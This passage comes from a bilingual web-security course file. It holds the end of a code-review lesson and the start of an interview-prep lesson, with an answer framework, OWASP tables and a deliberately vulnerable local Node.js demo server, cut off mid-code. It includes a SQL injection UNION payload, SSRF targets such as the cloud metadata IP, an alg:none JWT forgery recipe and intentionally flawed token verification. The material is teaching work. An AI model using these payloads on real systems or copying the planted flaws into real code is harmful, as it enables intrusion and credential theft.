</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Đừng bao giờ rà soát codebase thật theo thứ tự bảng chữ cái; hãy lập bản đồ điểm vào và middleware xác thực trước, rồi tập trung đọc các nguồn và đích rủi ro cao.</li>
<li>Kết hợp truy vết xuôi (từ <code>req.body</code>/<code>query</code>/<code>params</code> tới đích) với truy vết ngược (từ đích nhạy cảm lên mọi tuyến anh em) để không bỏ sót tuyến nào đi vòng qua chốt chặn.</li>
<li>Máy quét tự động dễ bỏ sót lỗi logic nghiệp vụ và lỗi tin client: luôn đặt server và CSDL làm nguồn chân lý duy nhất cho giá tiền, danh tính người gọi, chủ sở hữu tệp, kiểu MIME và trạng thái đơn hàng.</li>
<li>Đừng tin kiểm tra trên trình duyệt, thẻ input ẩn, dòng comment ghi "đã chặn mọi nơi" hay trạng thái cất sẵn cũ kỹ khi ra quyết định bảo mật và quyền riêng tư.</li>
<li>Luôn để ý dữ liệu bậc hai (cron job đọc cột CSDL do user tạo) và dùng câu lệnh SQL nguyên tử để chặn điều kiện tranh chấp trên ví tiền/mã giảm giá.</li>
<li>Khép lại mỗi phát hiện rà soát tay bằng PoC cục bộ gọn nhẹ, vá tận gốc trên toàn bộ nhánh anh em và viết bài test hồi quy vĩnh viễn bằng <code>node:test</code>.</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">
  <span class="lc-ico">🎯</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 10.4 — Câu hỏi phỏng vấn bảo mật</span><span class="lc-sub">Biến toàn bộ kỹ năng rà soát và vá lỗi từ Chương 1–10 thành câu trả lời sắc nét cho phỏng vấn thực tập OJT và backend.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">
  <span class="lc-ico">🏁</span>
  <span class="lc-body"><span class="lc-title">Áp dụng ở Dự án cuối khoá: 11.1 — Tìm mười lỗ hổng</span><span class="lc-sub">Đem ngay kỹ thuật truy vết luồng dữ liệu và săn lỗi tin client vào ứng dụng đặt lịch phòng khám cố ý có 10 lỗ hổng.</span></span>
</a>
<a class="link-card" href="/courses/doc-code-cu-va-refactor">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: Legacy Code — Đọc mã cũ, kiểm thử và tái cấu trúc</span><span class="lc-sub">Rèn thêm kỹ năng đọc nhanh kho mã nhiều tệp chưa quen và bọc test an toàn trước khi sửa mã.</span></span>
</a>
<a class="link-card" href="/courses/agile-teamwork">
  <span class="lc-ico">🤝</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: Software Teamwork — Agile, Scrum &amp; Code Review</span><span class="lc-sub">Học văn hoá góp ý PR xây dựng, quy trình CODEOWNERS và cách đội kỹ thuật phối hợp review mã ngoài thực tế.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Tài liệu chuẩn chính thức</span><span class="lc-sub">Tra cứu A01:2025 Phân quyền hỏng, A05:2025 Injection, A06:2025 Thiết kế kém an toàn và A10:2025 Xử lý ngoại lệ kém khi rà soát mã.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OWASP Node.js Security Cheat Sheet</span><span class="lc-sub">Cẩm nang chính thức của OWASP về các mẫu tăng cứng phía server cho Node.js để đối chiếu khi rà soát mã thủ công.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/test.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Node.js — Bộ chạy test tích hợp (node:test)</span><span class="lc-sub">Tài liệu chính thức giúp biến từng phát hiện khi rà soát mã nguồn thành bài test hồi quy tự động không cần cài gói ngoài.</span></span>
</a>
</div>
`,
    },
    {
      title: "10.4 — Security interview questions|||10.4 — Câu hỏi phỏng vấn bảo mật",
      slug: "sec-10-4-phong-van",
      type: "LESSON",
      isFreePreview: true,
      description: "Tổng hợp các câu hỏi phỏng vấn bảo mật hay gặp nhất cho vị trí thực tập OJT và backend Node.js/Spring Boot kèm khung trả lời R-E-F-T, 4 bài lab live-coding chạy thật trên máy và cách kể trải nghiệm xử lý lỗi bảo mật thuyết phục.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 10 · Lesson 10.4 · Security review for your project</span>
<h2>Security interviews test how you think under attack, not how fast you recite definitions</h2>
<p class="lead">Across Chapters 1 through 10, you have broken, fixed, scanned, and manually audited real web applications. Yet many candidates who can write solid Express, Next.js, or Spring Boot features freeze the moment an interviewer asks: <em>"How do you revoke a stolen JWT?"</em>, <em>"What is the difference between XSS, CSRF, and CORS?"</em>, or pastes a 50-line route handler on screen and says <em>"Spot the security bugs."</em> In this lesson, you will learn a repeatable 4-step answer framework (<strong>R-E-F-T</strong>), master the three highest-frequency question banks (OWASP Top 10:2025, Auth/Sessions/JWT, and real-world architecture/incident scenarios), run four local hands-on interview labs on <code>127.0.0.1</code> (a 5-bug live-coding audit, its full fix, an Auth/Session trade-off lab, and a 7-test <code>node:test</code> defense suite), and prepare crisp answers for OJT, fresher backend, and capstone defense panels.</p>

<h3>1. Why textbook definitions fail — the driving-test analogy and the R-E-F-T framework</h3>
<p>Think of a security interview like a practical driving exam. Nobody hands you a license just because you can recite <em>"red light means stop, yellow means slow down."</em> The examiner puts you behind the wheel at a busy intersection and watches whether you spot the motorbike cutting across your lane, brake in time, and explain why you checked your mirror first. Technical interviewers do the exact same thing: reciting <em>"SQL injection is when an attacker injects SQL"</em> gets zero credit. Interviewers want to see that you recognize a broken trust boundary, trace what an attacker can actually steal, choose the root-cause fix instead of a band-aid, and know the trade-offs.</p>
<p>You will face security questions in three real situations very soon: (1) your <strong>OJT / fresher backend interview</strong> for Node.js or Java/Spring Boot teams; (2) your <strong>SWP391 capstone project defense</strong>, where faculty reviewers ask how your app stops one student from reading another student's data or faking a payment; and (3) <strong>mid-project PR reviews and client audits</strong> once you join a real engineering team.</p>
<p><strong>What if you list a security feature on your CV without preparing for follow-up questions?</strong> Imagine writing <em>"Implemented JWT authentication and Cloudflare R2 file upload"</em> on your resume. Within ten seconds, the interviewer will ask: <em>"Where did you store the JWT on the frontend? What happens if a user changes their password — does the old JWT still work? What if someone uploads an SVG file containing JavaScript to your R2 bucket?"</em> If you hesitate or guess, the interviewer assumes you copy-pasted code without understanding it. If you answer cleanly in 45 seconds using a structured framework — and mention how you tested the fix — you immediately stand out above most junior candidates.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1 · R</span><span class="lz-t">Root cause (1 sentence)</span><span class="lz-d">Name the exact broken boundary and map it to OWASP Top 10:2025 (e.g., "Untrusted input concatenated into SQL syntax — A05:2025 Injection").</span></div>
<div class="lz-step"><span class="lz-k">Step 2 · E</span><span class="lz-t">Exploit &amp; impact</span><span class="lz-d">Give one concrete payload or tampered request and state what the attacker gains (leaked password hashes, another user's invoice, admin access, cloud keys).</span></div>
<div class="lz-step"><span class="lz-k">Step 3 · F</span><span class="lz-t">Fix at the root</span><span class="lz-d">State the exact server-side fix (parameterized query, per-record ownership filter, <code>HttpOnly</code> cookie, allow-list) plus one defence-in-depth layer.</span></div>
<div class="lz-step"><span class="lz-k">Step 4 · T</span><span class="lz-t">Test &amp; trade-off</span><span class="lz-d">Mention the regression test that locks the fix in CI and one nuance (e.g., JWT revocation needs a DB/Redis version check; UUIDs alone do not stop IDOR).</span></div>
</div>

<p>Security questions in backend interviews usually climb five predictable layers. Knowing which layer a question sits in helps you calibrate how deep to go:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Layer 1 · Core Web &amp; OWASP</span><span class="lz-v">SQLi, XSS, CSRF, CORS, IDOR/BOLA, SSRF, and what changed in OWASP Top 10:2025 vs. 2021. Almost every OJT and fresher interview starts here.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 2 · Auth, Crypto &amp; Sessions</span><span class="lz-v">Hashing vs. encryption vs. encoding, <code>scrypt</code>/<code>argon2</code>/<code>bcrypt</code> + salt, cookie flags (<code>HttpOnly</code>, <code>Secure</code>, <code>SameSite</code>), JWT storage and revocation, OAuth 2.0 pitfalls.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 3 · Live Code Review</span><span class="lz-v">The interviewer shares a 30–60 line route handler and asks you to spot bugs, explain the exploit, and rewrite the vulnerable lines on the spot.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 4 · Architecture &amp; Ops</span><span class="lz-v">Leaked <code>.env</code> in Git, safe S3/R2 uploads, <code>npm audit</code> triage, rate limiting behind nginx, safe logging without leaking tokens, headers and CSP.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 5 · Real Stories (STAR-S)</span><span class="lz-v">"Tell me about a real security bug you found, prevented, or fixed in your own project." This is where practical lab and project experience beats theory.</span></div>
</div>

<h3>2. The attacker's angle: four real breaches &amp; student-project findings you can cite</h3>
<p>When an interviewer asks <em>"Why does SSRF matter?"</em> or <em>"Why care about outdated dependencies?"</em>, backing your answer with a single verified real-world incident proves you understand real business impact rather than abstract trivia. Memorize the core mechanism — not trivia statistics — of these four famous, well-documented incidents:</p>
<ul>
<li><strong>Equifax (2017 — <code>CVE-2017-5638</code>, Apache Struts):</strong> A known remote code execution flaw in the Apache Struts web framework had a public patch available, yet an unpatched public-facing portal remained exposed and attackers extracted massive sensitive consumer data. <em>Use in interviews when asked about:</em> <strong>A03:2025 Software Supply Chain Failures</strong>, dependency scanning (<code>npm audit</code>, Dependabot), and timely patching (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>).</li>
<li><strong>Capital One (2019 — SSRF to AWS EC2 Instance Metadata Service <code>169.254.169.254</code>):</strong> A misconfigured web application firewall allowed Server-Side Request Forgery (SSRF) requests to reach the internal AWS metadata endpoint and retrieve temporary IAM credentials used to read S3 buckets. <em>Use in interviews when asked about:</em> <strong>A01:2025 Broken Access Control</strong> (note: SSRF was A10:2021 and merged into A01:2025!), cloud metadata protection (IMDSv2), and least-privilege IAM (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>).</li>
<li><strong>Log4Shell (2021 — <code>CVE-2021-44228</code>, Apache Log4j 2):</strong> Logging untrusted HTTP headers such as <code>User-Agent</code> through vulnerable Log4j versions triggered JNDI (Java Naming and Directory Interface) lookups to attacker-controlled servers, resulting in Remote Code Execution (RCE). <em>Use in interviews when asked about:</em> Java/Spring Boot security, log injection, and vulnerable transitive dependencies tracked via advisories/SBOM (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Lesson 8.3</a>, <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Lesson 9.1</a>).</li>
<li><strong>MOVEit Transfer (2023 — <code>CVE-2023-34362</code>, Progress Software):</strong> A critical SQL injection flaw in an enterprise managed file-transfer web app allowed unauthenticated attackers to run arbitrary SQL and compromise deployments across organizations. <em>Use in interviews when asked about:</em> why <strong>A05:2025 Injection</strong> (formerly A03:2021) still causes severe breaches even in mature commercial software (<a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Lesson 1.1</a>).</li>
</ul>

<div class="note-ct"><strong>Turning real student-project findings into STAR-S interview stories:</strong> Look at four real security findings recorded in a student production project (never share private company/project credentials or live domains in an interview — describe the architecture, threat, and fix generically; findings 1–2 are recreated in Demos 3–4 below, while findings 3–4 are real-project examples not run in this lesson's local demos):
<ul>
<li><strong>1. Password change did not revoke old JWTs / refresh tokens:</strong> Password reset incremented <code>roleVersion</code> in the database, and Socket.IO checked it, yet REST auth middleware and <code>/auth/refresh</code> never compared the token's <code>roleVersion</code> against the database — so a stolen token could still refresh for up to 30 days. <em>Fix:</em> centralized session-validity check (<code>401 SESSION_REVOKED</code>) across all REST/refresh paths, added "Log out all other devices," and wrote database regression tests proving old tokens die immediately.</li>
<li><strong>2. OAuth pre-account hijacking on unverified merge (found by reading source code, not observed in production):</strong> Merging Google/Facebook/Apple login into an existing <em>unverified</em> email/password account set <code>emailVerified: true</code> while keeping the pre-registered password, allowing whoever created the unverified account to log in afterwards. <em>Fix:</em> clear <code>password = null</code> whenever merging OAuth into an unverified account (and fixed a sibling timing-attack comparison on an internal role route using <code>crypto.timingSafeEqual</code>).</li>
<li><strong>3. Presigned upload <code>ContentType</code> &amp; unowned object keys (example from a real project, not in this lesson's local demos; reproduced in a local MinIO lab, no production exploitation observed):</strong> Two presigned upload routes signed client-supplied <code>ContentType</code> directly (allowing active HTML/SVG/JS) and an upload-complete route accepted another user's object key without checking ownership. <em>Fix:</em> one shared safe content-type normalizer downgrading active types to <code>application/octet-stream</code> plus strict ownership verification (storing each object key with <code>user_id</code> in the DB and matching prefix <code>key = uploads/&lt;userId&gt;/...</code> — implemented via a <code>keyBelongsToUser</code> helper) in both the completion API and scheduled cleanup cron so orphan-file cleanup cannot delete another user's objects.</li>
<li><strong>4. Third-party API key shipped to the browser (example from a real project, not in this lesson's local demos):</strong> Baking a <code>NEXT_PUBLIC_*</code> key into the frontend bundle exposed it to the browser and broke when the env var was missing at build time. <em>Fix:</em> moved calls behind a backend proxy route keeping the key strictly as a server-side runtime environment variable (<a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Lesson 7.4</a>).</li>
</ul>
<p><strong>How to tell any of these in 60 seconds using STAR-S:</strong> <em>Situation</em> (Node/Express + PostgreSQL app with JWT + OAuth) &rarr; <em>Threat</em> (attacker with stolen token could still refresh after password change) &rarr; <em>Action</em> (checked <code>roleVersion</code> across auth middleware and refresh endpoint, returning <code>401 SESSION_REVOKED</code>) &rarr; <em>Result</em> (old tokens invalidated immediately on password change) &rarr; <em>Safeguard</em> (added automated DB regression tests so future endpoints cannot skip the check).</p>
</div>

<h3>3. Question Bank A: OWASP Top 10:2025 &amp; core web vulnerabilities</h3>
<p>First, know the <strong>current OWASP Top 10:2025</strong> map and how it compares to 2021. Many interviewers still remember 2021 numbers (like A03 Injection or A10 SSRF), so mentioning <em>both</em> the 2025 slot and the 2021 change immediately signals that you stay up to date:</p>

<table>
<thead>
<tr><th>OWASP Top 10:2025</th><th>What changed vs. 2021</th><th>One-line interview hook</th></tr>
</thead>
<tbody>
<tr><td><strong>A01:2025 Broken Access Control</strong></td><td>Remains #1; <strong>SSRF (A10:2021) is now merged here</strong></td><td>Check authentication, role, AND per-record ownership on the server; allow-list outbound URLs.</td></tr>
<tr><td><strong>A02:2025 Security Misconfiguration</strong></td><td>Moved up from A05:2021</td><td>Hardened headers (CSP, HSTS, <code>nosniff</code>), strict CORS, no default creds, no stack traces in prod.</td></tr>
<tr><td><strong>A03:2025 Software Supply Chain Failures</strong></td><td><strong>New category</strong> (expands A06:2021 Vulnerable Components)</td><td>Lockfiles, <code>npm audit</code> triage, Dependabot/Renovate, watch <code>postinstall</code> scripts and typosquatting.</td></tr>
<tr><td><strong>A04:2025 Cryptographic Failures</strong></td><td>Moved from A02:2021</td><td>HTTPS everywhere, slow cost-tunable salted password hashing (memory-hard <code>Argon2id</code>/<code>scrypt</code>, or <code>bcrypt</code> with cost &ge; 12), secrets out of Git.</td></tr>
<tr><td><strong>A05:2025 Injection</strong></td><td>Moved from A03:2021</td><td>Parameterized SQL/ORM queries, avoid shell concatenation, context-aware output encoding for XSS.</td></tr>
<tr><td><strong>A06:2025 Insecure Design</strong></td><td>Moved from A04:2021</td><td>Threat modelling, server as source of truth for prices/workflows, rate limiting by design.</td></tr>
<tr><td><strong>A07:2025 Authentication Failures</strong></td><td>Same slot as A07:2021</td><td>Strong password policy, brute-force rate limit, MFA/passkeys, session/JWT revocation, safe OAuth merge.</td></tr>
<tr><td><strong>A08:2025 Software or Data Integrity Failures</strong></td><td>Same slot as A08:2021</td><td>Verify webhook signatures (HMAC), avoid unsafe deserialization, check CI/CD artifact integrity.</td></tr>
<tr><td><strong>A09:2025 Security Logging and Alerting Failures</strong></td><td>Same slot as A09:2021</td><td>Log auth/access failures with <code>requestId</code>, never log secrets/tokens, alert on 401/403 spikes.</td></tr>
<tr><td><strong>A10:2025 Mishandling of Exceptional Conditions</strong></td><td><strong>New category</strong></td><td>Fail closed (deny on error), avoid partial state/orphan files on exceptions, hide internal stack traces.</td></tr>
</tbody>
</table>

<p>Next, master the <strong>single most frequently confused trio in web interviews: XSS vs. CSRF vs. CORS</strong>. Keep this 4-row mental table ready:</p>

<table>
<thead>
<tr><th>Dimension</th><th>XSS (Cross-Site Scripting)</th><th>CSRF (Cross-Site Request Forgery)</th><th>CORS (Cross-Origin Resource Sharing)</th></tr>
</thead>
<tbody>
<tr><td><strong>What is it?</strong></td><td>An <strong>attack</strong>: attacker injects JavaScript that runs inside the victim's browser on your origin.</td><td>An <strong>attack</strong>: a malicious site tricks the victim's browser into sending an authenticated request (with cookies) to your site.</td><td>A <strong>browser security mechanism</strong>: response headers telling the browser which foreign origins may <em>read</em> responses from your API.</td></tr>
<tr><td><strong>Who is tricked?</strong></td><td>The browser trusts malicious content returned by <em>your</em> site.</td><td><em>Your server</em> trusts a state-changing request that the victim's browser sent unknowingly.</td><td>Misconfiguration (e.g., reflecting arbitrary <code>Origin</code> + <code>Credentials: true</code>) lets a foreign site read private API responses.</td></tr>
<tr><td><strong>Attacker's power</strong></td><td>Full JS control on your origin: read DOM, steal <code>localStorage</code> tokens, make any API call, read responses.</td><td>Can trigger state changes (transfer money, change email) if cookies attach automatically, usually <em>cannot</em> read the response.</td><td>Not an attack by itself; misconfigured CORS breaks the Same-Origin Policy (SOP) read boundary.</td></tr>
<tr><td><strong>Primary fix</strong></td><td>Context-aware HTML escaping, DOMPurify for rich HTML, strict CSP, <code>HttpOnly</code> cookies to limit token theft.</td><td><code>SameSite=Lax</code>/<code>Strict</code> cookies + anti-CSRF token (or non-cookie Bearer token) + never mutate state on <code>GET</code>.</td><td>Explicit allow-list of trusted origins; never reflect arbitrary <code>Origin</code> with <code>Access-Control-Allow-Credentials: true</code>.</td></tr>
</tbody>
</table>

<p>Here are the <strong>top 6 Question Bank A prompts</strong> answered with R-E-F-T:</p>
<ol>
<li><strong>"How does SQL injection work, and why are parameterized queries better than escaping quotes manually?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Concatenating user input into a SQL string lets data break out into SQL commands (<strong>A05:2025 Injection</strong>, formerly A03:2021). <strong>(E)</strong> Passing <code>' UNION SELECT email, password_hash FROM users --</code> into a search parameter dumps credentials. <strong>(F)</strong> Parameterized queries (<code>?</code> / <code>&#36;1</code>, or safe Prisma methods) send the SQL template and parameter values separately so the DB engine never parses input as SQL syntax — whereas manual quote-stripping fails on numeric contexts, alternate encodings, and edge cases. <strong>(T)</strong> Add a regression test with a <code>UNION</code> payload and run the DB user with least privilege (<a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Lesson 1.1</a>).</li>
<li><strong>"What are the three types of XSS, and how do you defend a Node + React/Next.js app?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Stored XSS saves attacker script in the DB; Reflected XSS echoes input immediately in the HTTP response; DOM XSS inserts untrusted client data into dangerous DOM sinks like <code>innerHTML</code>. <strong>(E)</strong> Payload runs in victim's browser origin, stealing <code>localStorage</code> JWTs or calling privileged endpoints. <strong>(F)</strong> Rely on auto-escaping templates/JSX, avoid <code>dangerouslySetInnerHTML</code> (or sanitize HTML/Markdown via DOMPurify / <code>sanitize-html</code>), validate URL schemes (block <code>javascript:</code>), add strict <code>Content-Security-Policy</code>, and keep session tokens in <code>HttpOnly</code> cookies. <strong>(T)</strong> Automated test asserting <code>&lt;script&gt;</code> is entity-escaped and CSP header is present (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>).</li>
<li><strong>"Explain IDOR / BOLA. Does replacing auto-increment IDs with UUIDs fix it?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Broken Object Level Authorization (<strong>A01:2025</strong>) happens when an authenticated endpoint fetches or modifies a record by ID without verifying that the logged-in user owns it. <strong>(E)</strong> User An calls <code>GET /api/invoices/inv-2</code> with An's valid token and reads Binh's private invoice. <strong>(F)</strong> Scope every query and mutation on the server with <code>WHERE id = ? AND owner_id = ?</code> using <code>req.user.id</code> from the verified session (or explicit admin role check). <strong>(T)</strong> UUIDs only make IDs harder to guess — they leak via logs, Referer headers, or shared URLs, so they are defence in depth, never a substitute for server-side ownership checks (<a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Lesson 3.1</a>).</li>
<li><strong>"Does <code>SameSite=Lax</code> completely eliminate CSRF?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Explicitly setting <code>SameSite=Lax</code> stops browsers from attaching cookies on cross-site <code>POST</code>/<code>PUT</code>/<code>DELETE</code> requests and background <code>fetch</code>, blocking classic form CSRF (note: if you <em>omit</em> <code>SameSite</code> and rely on Chrome's default Lax behavior, Chrome allows a temporary ~2-minute "Lax+POST" window for top-level cross-site POSTs — always set <code>SameSite=Lax</code> explicitly). <strong>(E)</strong> However, <code>SameSite=Lax</code> still attaches cookies on top-level cross-site <code>GET</code> navigations (so a state-changing <code>GET /delete?id=5</code> is still vulnerable) and does not block requests from a compromised sibling subdomain on the same site. <strong>(F)</strong> Keep <code>GET</code> strictly read-only, set <code>SameSite=Lax</code> (or <code>Strict</code>) explicitly, and add an anti-CSRF token (or custom header / Fetch Metadata check) for sensitive state-changing cookie endpoints. <strong>(T)</strong> Verify <code>Set-Cookie</code> flags and test rejected cross-site mutations in CI (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>).</li>
<li><strong>"What is SSRF and how do you defend a URL-preview or webhook feature?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Server-Side Request Forgery (now under <strong>A01:2025 Broken Access Control</strong>, formerly A10:2021) occurs when the server fetches a client-supplied URL without restricting destinations. <strong>(E)</strong> Attacker supplies <code>http://169.254.169.254/latest/meta-data/</code> or internal <code>http://127.0.0.1:6379</code> to reach cloud IAM keys or internal Redis/admin services. <strong>(F)</strong> Allow-list exact protocols (<code>https:</code>) and trusted domains where possible; otherwise resolve DNS and block loopback, link-local (<code>169.254.0.0/16</code>), and private RFC1918 IP ranges, disable blind redirects, and enforce AWS IMDSv2. <strong>(T)</strong> Unit-test URL validation with loopback, metadata IP, and redirect cases (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>).</li>
<li><strong>"What is mass assignment (auto-binding), and how do you stop a client from sending <code>role</code> or <code>price</code>?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Mass assignment (<strong>A01:2025 Broken Access Control</strong> / <strong>A06:2025 Insecure Design</strong>) happens when a backend spreads raw <code>req.body</code> straight into a database write or ORM model (e.g., <code>prisma.user.update({ data: req.body })</code>) without filtering fields. <strong>(E)</strong> An attacker edits their profile with <code>{"name":"An","role":"admin"}</code> to escalate privileges, or posts <code>{"productId":"p1","price":0}</code> at checkout to pay nothing. <strong>(F)</strong> Validate and explicitly allow-list only user-editable fields (using a DTO or schema validator like Zod picking <code>{ name, bio }</code>), and always derive authoritative fields (<code>role</code>, <code>price</code>, <code>total</code>, <code>ownerId</code>) strictly on the server from the DB and verified session. <strong>(T)</strong> Add a regression test sending <code>{"role":"admin"}</code> to <code>PATCH /api/profile</code> (and a tampered <code>price</code> to checkout) asserting the privileged fields are rejected or ignored and unchanged in the DB (<a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Lesson 3.3</a>).</li>
</ol>

<div class="pitfall co-tieu-de"><p><strong>Trap — telling an interviewer that "CORS blocks attackers from calling my API."</strong> CORS is enforced <strong>only by web browsers</strong> to protect users from malicious web pages reading cross-origin responses. An attacker running <code>curl</code>, Postman, Python, or a Node script ignores CORS completely and can send any HTTP request directly to your backend. Never treat CORS as authentication or authorization — your server must still verify sessions, roles, and ownership on every protected endpoint (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a>).</p></div>

<h3>4. Hands-on Live-Coding Interview Lab (Parts 1 &amp; 2): Spot, exploit, and fix 5 classic bugs locally</h3>
<p>In real Node.js backend interviews, you are often shown a compact server snippet and asked: <em>"Find the security bugs, explain how each one is exploited, and fix them."</em> Rather than reading static code on slides, let us run a deliberately vulnerable 5-bug interview server locally on <code>127.0.0.1</code>, watch all 5 exploits succeed, and then run the fixed version to see all 5 blocked.</p>

<div class="callout warn"><strong>Ethics &amp; safety rule for all demos in this lesson:</strong> Every demo in this lesson binds strictly to <code>127.0.0.1</code> (local loopback) using an in-memory SQLite database and a local mock metadata server on <code>127.0.0.1:18575</code>/<code>18576</code>, then shuts down immediately in <code>finally</code>. Never run exploits, forged tokens, or SSRF probes against any website, school portal, or cloud server you do not own or have explicit written authorization to test.</div>

<p>Quick Node.js syntax note before Demo 1: <code>Buffer.from(str, 'base64url')</code> encodes/decodes URL-safe Base64 used in JWT headers and payloads; built-in <code>node:sqlite</code> (<code>DatabaseSync</code>) works without extra flags on Node &ge; 22.13 / 23.4 (printing an <code>ExperimentalWarning</code> is normal; on Node 22.5–22.12 pass <code>--experimental-sqlite</code>). Before reading <code>BUG 4</code>, recall that a JWT has three dot-separated parts: <code>base64url(header).base64url(payload).signature</code>. In an <code>alg:none</code> forgery, an attacker edits the header to <code>{"alg":"none","typ":"JWT"}</code>, sets the payload to <code>{"sub":"u-an","role":"admin"}</code>, and leaves the signature empty — producing <code>header.payload.</code> (ending with a trailing dot). Older or misconfigured JWT libraries accepted this because RFC 7519 included an unsecured <code>"none"</code> algorithm and they trusted the token's <code>header.alg</code> to decide whether to skip signature verification. <em>Note:</em> Demos 1 and 2 write a minimal custom <code>verifyToken*</code> helper with <code>node:crypto</code> strictly for teaching clarity with zero external packages; in production, never hand-roll JWT verification — use a vetted library (such as <code>jose</code> or <code>jsonwebtoken</code>) with a pinned algorithm allow-list (e.g., <code>algorithms: ['HS256']</code> or <code>['RS256']</code>). Look closely at the 5 bugs marked <code>BUG 1</code> through <code>BUG 5</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-4-phong-van/01-live-coding-audit-vuln.mjs</span>
<span class="tok-comment">// Local-only interview demo (127.0.0.1:18571 + mock metadata 127.0.0.1:18575).</span>
<span class="tok-comment">// Simulates a 5-bug live-coding snippet interviewers show candidates and proves each exploit.</span>
import http from 'node:http';
import crypto from 'node:crypto';
import { DatabaseSync } from 'node:sqlite';

const APP_PORT = 18571;
const META_PORT = 18575;
const JWT_SECRET = 'demo-interview-secret-do-not-hardcode';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id TEXT PRIMARY KEY, email TEXT, password_hash TEXT, role TEXT);
  CREATE TABLE books (id INTEGER PRIMARY KEY, title TEXT);
  CREATE TABLE invoices (id TEXT PRIMARY KEY, owner_id TEXT, total INTEGER, note TEXT);

  INSERT INTO users VALUES
    ('u-an', 'an@student.local', 'scrypt:demo-hash-an', 'student'),
    ('u-binh', 'binh@student.local', 'scrypt:demo-hash-binh', 'student'),
    ('u-admin', 'admin@lab.local', 'scrypt:demo-hash-admin', 'admin');
  INSERT INTO books VALUES (1, 'Node.js Security Basics'), (2, 'PostgreSQL Internals');
  INSERT INTO invoices VALUES
    ('inv-1', 'u-an', 200000, 'An lab fee'),
    ('inv-2', 'u-binh', 1250000, 'Binh tuition fee (PRIVATE)');
&#96;);

function b64url(obj) {
  return Buffer.from(JSON.stringify(obj)).toString('base64url');
}

function signHs256(payload) {
  const header = b64url({ alg: 'HS256', typ: 'JWT' });
  const body = b64url(payload);
  const sig = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{header}.&#36;{body}&#96;).digest('base64url');
  return &#96;&#36;{header}.&#36;{body}.&#36;{sig}&#96;;
}

<span class="tok-comment">// BUG 4: Trusts header.alg === 'none' and skips signature check!</span>
function verifyTokenVuln(authHeader) {
  const token = (authHeader || '').replace(/^Bearer /, '');
  const parts = token.split('.');
  if (parts.length !== 3) return null;
  try {
    const header = JSON.parse(Buffer.from(parts[0], 'base64url').toString('utf8'));
    const payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
    if (header.alg === 'none') return payload; <span class="tok-comment">// VULNERABLE!</span>
    const expected = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest('base64url');
    return parts[2] === expected ? payload : null;
  } catch {
    return null;
  }
}

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; {
      try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); }
    });
  });
}

function sendJson(res, status, data) {
  res.writeHead(status, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(data));
}

<span class="tok-comment">// Local loopback mock simulating cloud EC2 metadata (169.254.169.254)</span>
const mockMetadataServer = http.createServer((req, res) =&gt; {
  if (req.url === '/latest/meta-data/iam/credentials') {
    return sendJson(res, 200, { AccessKeyId: 'ASIA-DEMO-TEMP-KEY', SecretAccessKey: 'DEMO-INTERNAL-SECRET' });
  }
  sendJson(res, 404, { error: 'NOT_FOUND' });
});

const vulnApp = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{APP_PORT}&#96;);

